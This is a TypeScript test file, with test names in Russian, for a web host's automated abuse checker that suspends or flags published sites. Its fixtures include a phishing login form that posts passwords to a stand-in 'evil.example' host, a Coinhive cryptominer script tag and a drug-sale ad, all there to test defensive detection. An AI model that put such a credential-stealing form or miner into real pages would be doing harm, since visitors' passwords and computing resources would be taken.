import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { lstat, mkdir, mkdtemp, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import path from "node:path";
import test from "node:test";

const root = await mkdtemp(path.join(tmpdir(), "webnestdev-abuse-check-"));
process.env.WEBNESTDEV_DATA_DIR = path.join(root, "data");
process.env.WEBNESTDEV_SITES_DIR = path.join(root, "sites");
process.env.WEBNESTDEV_STORAGE = "json";
process.env.WEBNESTDEV_NODE_ID = "abuse-check-test";
process.env.HOSTING_ENABLED = "1";
delete process.env.DATABASE_URL;
delete process.env.WEB_RISK_API_KEY;
delete process.env.URLHAUS_AUTH_KEY;
delete process.env.SUPPORT_EMAIL_TO;
process.env.HOSTING_ABUSE_AI = "0";

const { createUser } = await import("../../auth/auth-store.js");
const { createProject } = await import("../../project-store.js");
const { beginPublish, createSite, finishPublish, getSite } = await import("../site-store.js");
const { ensureSiteLayout, hostingCurrentLink, hostingReleaseDir, switchCurrent } = await import("../paths.js");
const { saveHostingAbuseCheck } = await import("./store.js");
const { getHostingAbuseCheck } = await import("./store.js");
const { runAbuseCheckForSite } = await import("./service.js");

test.after(async () => {
  await rm(root, { recursive: true, force: true });
});

async function makeSite(email: string, slug: string) {
  const user = await createUser(email, "long-password-12345");
  const project = await createProject("Сайт " + slug, undefined, user.id, { node: process.env.WEBNESTDEV_NODE_ID });
  const site = await createSite({ projectId: project.id, userId: user.id, nodeId: process.env.WEBNESTDEV_NODE_ID as string, slug });
  return { user, project, site };
}

async function addRelease(siteId: string, userId: string, slug: string, html: string): Promise<{ site: Awaited<ReturnType<typeof getSite>>; releaseId: string }> {
  const started = await beginPublish({ siteId, userId, kind: "instant-site", nodeId: process.env.WEBNESTDEV_NODE_ID as string });
  const dir = hostingReleaseDir(slug, started.release.id);
  await ensureSiteLayout(slug);
  await mkdir(dir, { recursive: true });
  await writeFile(path.join(dir, "index.html"), html);
  await switchCurrent(slug, started.release.id);
  const finished = await finishPublish({
    siteId,
    releaseId: started.release.id,
    userId,
    kind: "instant-site",
    bytes: html.length,
    files: 1,
    sha256: createHash("sha256").update(html).digest("hex"),
    manifestJson: JSON.stringify({ files: [] }),
  });
  return { site: finished.site, releaseId: started.release.id };
}

test("критическая находка снимает сайт, убирает current и сохраняет результат", async () => {
  const { user, site } = await makeSite("phish-owner@example.test", "phish-site");
  const html = "<html><body><h1>Вход</h1><form action=\"https://evil.example/collect\"><input type=\"password\" name=\"password\"></form></body></html>";
  await addRelease(site.id, user.id, site.slug, html);

  const check = await runAbuseCheckForSite(site.id, { skipAi: true, now: "2026-12-20T10:00:00.000Z" });
  assert.ok(check);
  assert.equal(check?.status, "blocked");
  assert.equal(check?.action, "suspended");
  assert.equal(check?.host, "phish-site.host.nestdev.ru");
  assert.equal(check?.checkedAt, "2026-12-20T10:00:00.000Z");
  assert.ok(check?.findings.some(finding => finding.severity === "critical" && finding.category === "phishing"));
  assert.equal(check?.sources.heuristics.state, "ok");

  const updatedSite = await getSite(site.id);
  assert.equal(updatedSite?.status, "suspended");
  assert.match(updatedSite?.suspendReason ?? "", /Автопроверка/);
  await assert.rejects(() => lstat(hostingCurrentLink(site.slug)));
  const stored = await getHostingAbuseCheck(site.id);
  assert.equal(stored?.status, "blocked");
  assert.equal(stored?.action, "suspended");
});

test("предупреждение только помечает сайт и оставляет его опубликованным", async () => {
  const { user, site } = await makeSite("suspicious-owner@example.test", "suspicious-site");
  const html = "<html><body><p>Срочно продам мефедрон, звоните.</p></body></html>";
  await addRelease(site.id, user.id, site.slug, html);

  const check = await runAbuseCheckForSite(site.id, { skipAi: true });
  assert.equal(check?.status, "suspicious");
  assert.equal(check?.action, "flagged");
  assert.equal((await getSite(site.id))?.status, "live");
  assert.ok((await lstat(hostingCurrentLink(site.slug))).isSymbolicLink());
});

test("чистый сайт проходит проверку без действий", async () => {
  const { user, site } = await makeSite("clean-owner@example.test", "clean-site");
  const html = "<html><head><title>Кофейня</title></head><body><h1>Кофе</h1><p>Открыто ежедневно.</p></body></html>";
  await addRelease(site.id, user.id, site.slug, html);

  const check = await runAbuseCheckForSite(site.id, { skipAi: true });
  assert.equal(check?.status, "clean");
  assert.equal(check?.action, "none");
  assert.deepEqual(check?.findings, []);
  assert.equal(check?.sources.ai.state, "skipped");
  assert.equal((await getSite(site.id))?.status, "live");
});

test("устаревший релиз с нарушением не снимает уже переключённый сайт", async () => {
  const { user, site } = await makeSite("stale-owner@example.test", "stale-site");
  const badHtml = "<html><body><script src=\"https://coinhive.com/lib/coinhive.min.js\"></script></body></html>";
  const first = await addRelease(site.id, user.id, site.slug, badHtml);
  const cleanHtml = "<html><body><p>Новая чистая версия сайта.</p></body></html>";
  await addRelease(site.id, user.id, site.slug, cleanHtml);

  const check = await runAbuseCheckForSite(site.id, { releaseId: first.releaseId, skipAi: true });
  assert.equal(check?.status, "blocked");
  assert.equal(check?.action, "none");
  assert.match(check?.actionNote ?? "", /не активен/);
  assert.equal((await getSite(site.id))?.status, "live");
});

test("выключенная автопроверка не запускается, а ручной запуск с ignoreDisabled работает", async () => {
  const { user, site } = await makeSite("switch-owner@example.test", "switch-site");
  await addRelease(site.id, user.id, site.slug, "<html><body><p>Чистый сайт.</p></body></html>");
  process.env.HOSTING_ABUSE_CHECK = "0";
  try {
    assert.equal(await runAbuseCheckForSite(site.id, { skipAi: true }), null);
    const manual = await runAbuseCheckForSite(site.id, { skipAi: true, ignoreDisabled: true });
    assert.equal(manual?.status, "clean");
  } finally {
    delete process.env.HOSTING_ABUSE_CHECK;
  }
});

test("сохранённую проверку можно получить по ID сайта", async () => {
  const { user, site } = await makeSite("store-owner@example.test", "store-site");
  const now = new Date().toISOString();
  await saveHostingAbuseCheck({
    siteId: site.id,
    releaseId: "release-1",
    slug: site.slug,
    userId: user.id,
    host: site.slug + ".host.nestdev.ru",
    status: "suspicious",
    findings: [],
    sources: {
      heuristics: { state: "ok" },
      webRisk: { state: "skipped", detail: "ключ не задан" },
      urlhaus: { state: "skipped" },
      ai: { state: "ok", detail: "verdict=allow" },
    },
    contentSha256: "abc",
    action: "flagged",
    actionNote: "",
    checkedAt: now,
    updatedAt: now,
  });
  const stored = await getHostingAbuseCheck(site.id);
  assert.equal(stored?.status, "suspicious");
  assert.equal(stored?.sources.webRisk.detail, "ключ не задан");
});
